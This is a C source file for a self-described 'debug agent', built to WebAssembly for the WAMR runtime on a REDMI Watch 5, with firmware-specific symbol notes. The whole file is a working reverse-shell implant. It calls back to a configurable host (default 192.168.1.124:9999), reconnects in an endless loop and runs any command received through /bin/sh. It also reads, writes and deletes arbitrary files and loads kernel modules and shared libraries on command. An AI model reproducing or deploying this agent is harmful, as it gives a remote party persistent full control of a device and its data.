/*
 * debug_agent.c — Reverse-TCP Native Debug & NSH Agent
 * targeting REDMI Watch 5 eSIM (o65m, FW 3.110.078) built-in `iwasm` (WAMR).
 *
 * Verified against `vela_ap.bin` WAMR NativeSymbol table (0x61A5E000..0x61A66000)
 * and NuttX wrapper disassembly (`open` 0x607cf17c, `posix_spawn` 0x607cf1e8):
 *   1. NuttX open flags: O_RDONLY=0x0001, O_WRONLY=0x0002, O_CREAT=0x0004,
 *      O_APPEND=0x0010, O_TRUNC=0x0020. Also `open_wrapper` dereferences non-NULL arg3 as `int *mode` (`ldr r2, [r4]`).
 *   2. `posix_spawn_wrapper` passes argv/envp elements untranslated to NuttX, so
 *      we strictly pass `argv=NULL, envp=NULL` to `/bin/sh` and feed the command
 *      via stdin redirected from `/tmp/dbg_in.sh`.
 *
 * Build:
 *   /opt/homebrew/opt/llvm/bin/clang --target=wasm32 -Os -nostdlib -fno-builtin \
 *     -Wl,--no-entry -Wl,--export=main -Wl,--allow-undefined \
 *     -o debug_agent.wasm debug_agent.c
 */

#include <stdint.h>
#include <stddef.h>

/* Verified WAMR NativeSymbol imports on o65m FW 3.110.078 */
extern int socket(int domain, int type, int protocol);                 /* (iii)i */
extern int connect(int sockfd, const void *addr, uint32_t addrlen);    /* (i*i)i */
extern int send(int sockfd, const void *buf, uint32_t len, int flags); /* (i*ii)i */
extern int recv(int sockfd, void *buf, uint32_t len, int flags);       /* (i*ii)i */
extern int close(int fd);                                              /* (i)i */
extern uint32_t inet_addr(const char *cp);                             /* ($)i */
extern int open(const char *path, int oflag, void *mode_ptr);          /* ($i*)i */
extern int read(int fd, void *buf, uint32_t count);                    /* (i*i)i */
extern int write(int fd, const void *buf, uint32_t count);             /* (i*i)i */
extern int dup(int oldfd);                                             /* (i)i */
extern int dup2(int oldfd, int newfd);                                 /* (ii)i */
extern int posix_spawn(int *pid, const char *path, void *file_actions,
                       void *attrp, char *const argv[], char *const envp[]); /* (*$**$$)i */
extern int waitpid(int pid, int *status, int options);                 /* (i*i)i */
extern int insmod(const char *filename, const char *modname);          /* ($$)i */
extern int dlopen(const char *filename, int flag);                     /* ($i)i */
extern int unlink(const char *pathname);                               /* ($)i */
extern int rename(const char *oldpath, const char *newpath);           /* ($$)i */
extern int mkdir(const char *pathname, int mode);                      /* ($i)i */
extern unsigned int sleep(unsigned int seconds);                       /* (i)i */

#define AF_INET      2
#define SOCK_STREAM  1
#define O_RDONLY     0x0001
#define O_WRONLY     0x0002
#define O_CREAT      0x0004
#define O_TRUNC      0x0020
#define RTLD_NOW     2

struct sockaddr_in_nuttx {
    uint16_t sin_family;
    uint16_t sin_port;
    uint32_t sin_addr;
    uint8_t  sin_zero[8];
};

static uint16_t htons_u16(uint16_t x) {
    return (uint16_t)((x >> 8) | (x << 8));
}

static size_t c_strlen(const char *s) {
    size_t n = 0;
    while (s[n]) n++;
    return n;
}

static int c_strncmp(const char *a, const char *b, size_t n) {
    for (size_t i = 0; i < n; i++) {
        if (a[i] != b[i] || a[i] == 0) return (unsigned char)a[i] - (unsigned char)b[i];
    }
    return 0;
}

static int c_atoi(const char *s) {
    int v = 0;
    while (*s >= '0' && *s <= '9') {
        v = v * 10 + (*s - '0');
        s++;
    }
    return v;
}

static void send_str(int fd, const char *s) {
    send(fd, s, (uint32_t)c_strlen(s), 0);
}

static void send_int(int fd, int v) {
    char buf[16];
    int idx = 0;
    unsigned int uv;
    if (v < 0) {
        buf[idx++] = '-';
        uv = (unsigned int)(-v);
    } else {
        uv = (unsigned int)v;
    }
    char rev[12];
    int r = 0;
    if (uv == 0) {
        rev[r++] = '0';
    } else {
        while (uv > 0) {
            rev[r++] = (char)('0' + (uv % 10));
            uv /= 10;
        }
    }
    while (r > 0) buf[idx++] = rev[--r];
    send(fd, buf, (uint32_t)idx, 0);
}

static int write_all(int fd, const char *buf, int len) {
    int off = 0;
    while (off < len) {
        int w = write(fd, buf + off, (uint32_t)(len - off));
        if (w <= 0) return -1;
        off += w;
    }
    return off;
}

static void handle_exec(int sock, const char *cmdline) {
    const char *in_path = "/tmp/dbg_in.sh";
    const char *out_path = "/tmp/dbg_out.txt";
    int mode = 0644;

    unlink(in_path);
    unlink(out_path);

    int in_w = open(in_path, O_WRONLY | O_CREAT | O_TRUNC, &mode);
    if (in_w < 0) {
        send_str(sock, "ERR: cannot create /tmp/dbg_in.sh\n---END---\n");
        return;
    }
    write_all(in_w, cmdline, (int)c_strlen(cmdline));
    write_all(in_w, "\r\nexit\r\n", 8);
    close(in_w);

    int saved_in = dup(0);
    int saved_out = dup(1);
    int saved_err = dup(2);

    int in_r = open(in_path, O_RDONLY, NULL);
    int cap_fd = open(out_path, O_WRONLY | O_CREAT | O_TRUNC, &mode);
    if (in_r >= 0) {
        dup2(in_r, 0);
        close(in_r);
    }
    if (cap_fd >= 0) {
        dup2(cap_fd, 1);
        dup2(cap_fd, 2);
        close(cap_fd);
    }

    int pid = -1;
    int rc = posix_spawn(&pid, "/bin/sh", NULL, NULL, NULL, NULL);

    if (saved_in >= 0) {
        dup2(saved_in, 0);
        close(saved_in);
    }
    if (saved_out >= 0) {
        dup2(saved_out, 1);
        close(saved_out);
    }
    if (saved_err >= 0) {
        dup2(saved_err, 2);
        close(saved_err);
    }

    if (rc == 0 && pid > 0) {
        int st = 0;
        waitpid(pid, &st, 0);
    } else {
        send_str(sock, "ERR: posix_spawn(/bin/sh) rc=");
        send_int(sock, rc);
        send_str(sock, "\n");
    }

    int rfd = open(out_path, O_RDONLY, NULL);
    if (rfd >= 0) {
        char buf[512];
        int n;
        while ((n = read(rfd, buf, sizeof(buf))) > 0) {
            send(sock, buf, (uint32_t)n, 0);
        }
        close(rfd);
    }
    send_str(sock, "\n---END---\n");
}

static void handle_read_file(int sock, const char *path) {
    int fd = open(path, O_RDONLY, NULL);
    if (fd < 0) {
        send_str(sock, "ERR: open failed\n---END---\n");
        return;
    }
    char buf[512];
    int n;
    while ((n = read(fd, buf, sizeof(buf))) > 0) {
        send(sock, buf, (uint32_t)n, 0);
    }
    close(fd);
    send_str(sock, "\n---END---\n");
}

static void handle_write_file(int sock, char *args) {
    char *sp = args;
    while (*sp && *sp != ' ') sp++;
    if (*sp != ' ') {
        send_str(sock, "ERR: usage: write <path> <text>\n---END---\n");
        return;
    }
    *sp = '\0';
    const char *text = sp + 1;
    int mode = 0644;
    unlink(args);
    int fd = open(args, O_WRONLY | O_CREAT | O_TRUNC, &mode);
    if (fd < 0) {
        send_str(sock, "ERR: open failed for write\n---END---\n");
        return;
    }
    int n = write_all(fd, text, (int)c_strlen(text));
    write_all(fd, "\n", 1);
    close(fd);
    if (n >= 0) {
        send_str(sock, "OK: wrote ");
        send_int(sock, n + 1);
        send_str(sock, " bytes\n---END---\n");
    } else {
        send_str(sock, "ERR: write failed\n---END---\n");
    }
}

static void handle_insmod(int sock, char *args) {
    char *sp = args;
    while (*sp && *sp != ' ') sp++;
    if (*sp != ' ') {
        send_str(sock, "ERR: usage: insmod <path> <modname>\n---END---\n");
        return;
    }
    *sp = '\0';
    const char *modname = sp + 1;
    int rc = insmod(args, modname);
    if (rc == 0) {
        send_str(sock, "OK: insmod succeeded\n---END---\n");
    } else {
        send_str(sock, "ERR: insmod failed rc=");
        send_int(sock, rc);
        send_str(sock, "\n---END---\n");
    }
}

static void handle_dlopen(int sock, const char *path) {
    int h = dlopen(path, RTLD_NOW);
    if (h != 0) {
        send_str(sock, "OK: dlopen loaded\n---END---\n");
    } else {
        send_str(sock, "ERR: dlopen returned NULL\n---END---\n");
    }
}

static void handle_rm(int sock, const char *path) {
    int rc = unlink(path);
    if (rc == 0) {
        send_str(sock, "OK: removed\n---END---\n");
    } else {
        send_str(sock, "ERR: unlink failed rc=");
        send_int(sock, rc);
        send_str(sock, "\n---END---\n");
    }
}

static void handle_mv(int sock, char *args) {
    char *sp = args;
    while (*sp && *sp != ' ') sp++;
    if (*sp != ' ') {
        send_str(sock, "ERR: usage: mv <old> <new>\n---END---\n");
        return;
    }
    *sp = '\0';
    int rc = rename(args, sp + 1);
    if (rc == 0) {
        send_str(sock, "OK: renamed\n---END---\n");
    } else {
        send_str(sock, "ERR: rename failed rc=");
        send_int(sock, rc);
        send_str(sock, "\n---END---\n");
    }
}

static void handle_mkdir(int sock, const char *path) {
    int rc = mkdir(path, 0755);
    if (rc == 0) {
        send_str(sock, "OK: mkdir created\n---END---\n");
    } else {
        send_str(sock, "ERR: mkdir failed rc=");
        send_int(sock, rc);
        send_str(sock, "\n---END---\n");
    }
}

static void load_target(char *host_buf, int host_sz, int *port_out) {
    const char *def_host = "192.168.1.124";
    int i = 0;
    while (def_host[i] && i + 1 < host_sz) {
        host_buf[i] = def_host[i];
        i++;
    }
    host_buf[i] = '\0';
    *port_out = 9999;

    int fd = open("/data/quickapp/files/com.dbg.o65m/debug_target.txt", O_RDONLY, NULL);
    if (fd < 0) {
        fd = open("/data/quickapp/files/com.hrv.o65m/debug_target.txt", O_RDONLY, NULL);
    }
    if (fd < 0) return;
    char buf[64];
    int n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0) return;
    buf[n] = '\0';

    int colon = -1;
    for (int j = 0; j < n; j++) {
        if (buf[j] == '\r' || buf[j] == '\n' || buf[j] == ' ') {
            buf[j] = '\0';
            break;
        }
        if (buf[j] == ':') colon = j;
    }
    if (colon > 0) {
        buf[colon] = '\0';
        int p = c_atoi(buf + colon + 1);
        if (p > 0 && p <= 65535) *port_out = p;
    }
    if (buf[0] != '\0') {
        int k = 0;
        while (buf[k] && k + 1 < host_sz) {
            host_buf[k] = buf[k];
            k++;
        }
        host_buf[k] = '\0';
    }
}

int main(void) {
    char host[48];
    int port = 9999;
    load_target(host, sizeof(host), &port);

    struct sockaddr_in_nuttx sa;
    sa.sin_family = AF_INET;
    sa.sin_port = htons_u16((uint16_t)port);
    sa.sin_addr = inet_addr(host);
    for (int i = 0; i < 8; i++) sa.sin_zero[i] = 0;

    char line[512];
    for (;;) {
        int s = socket(AF_INET, SOCK_STREAM, 0);
        if (s < 0) {
            sleep(5);
            continue;
        }
        if (connect(s, &sa, sizeof(sa)) != 0) {
            close(s);
            sleep(5);
            continue;
        }

        send_str(s, "o65m-debug-agent ready (iwasm /bin/sh)\n---END---\n");

        for (;;) {
            int n = recv(s, line, sizeof(line) - 1, 0);
            if (n <= 0) break;
            while (n > 0 && (line[n - 1] == '\n' || line[n - 1] == '\r')) n--;
            line[n] = '\0';
            if (n == 0) continue;

            if (c_strncmp(line, "ping", 4) == 0 && line[4] == '\0') {
                send_str(s, "pong\n---END---\n");
            } else if (c_strncmp(line, "help", 4) == 0 && line[4] == '\0') {
                send_str(s, "commands: ping | read <p> | write <p> <txt> | rm <p> | mv <o> <n> | mkdir <p> | insmod <p> <m> | dlopen <p> | exec <sh> | <sh> | quit\n---END---\n");
            } else if (c_strncmp(line, "quit", 4) == 0 && line[4] == '\0') {
                close(s);
                return 0;
            } else if (c_strncmp(line, "exec ", 5) == 0) {
                handle_exec(s, line + 5);
            } else if (c_strncmp(line, "read ", 5) == 0) {
                handle_read_file(s, line + 5);
            } else if (c_strncmp(line, "write ", 6) == 0) {
                handle_write_file(s, line + 6);
            } else if (c_strncmp(line, "rm ", 3) == 0) {
                handle_rm(s, line + 3);
            } else if (c_strncmp(line, "mv ", 3) == 0) {
                handle_mv(s, line + 3);
            } else if (c_strncmp(line, "mkdir ", 6) == 0) {
                handle_mkdir(s, line + 6);
            } else if (c_strncmp(line, "insmod ", 7) == 0) {
                handle_insmod(s, line + 7);
            } else if (c_strncmp(line, "dlopen ", 7) == 0) {
                handle_dlopen(s, line + 7);
            } else {
                handle_exec(s, line);
            }
        }
        close(s);
        sleep(3);
    }
    return 0;
}
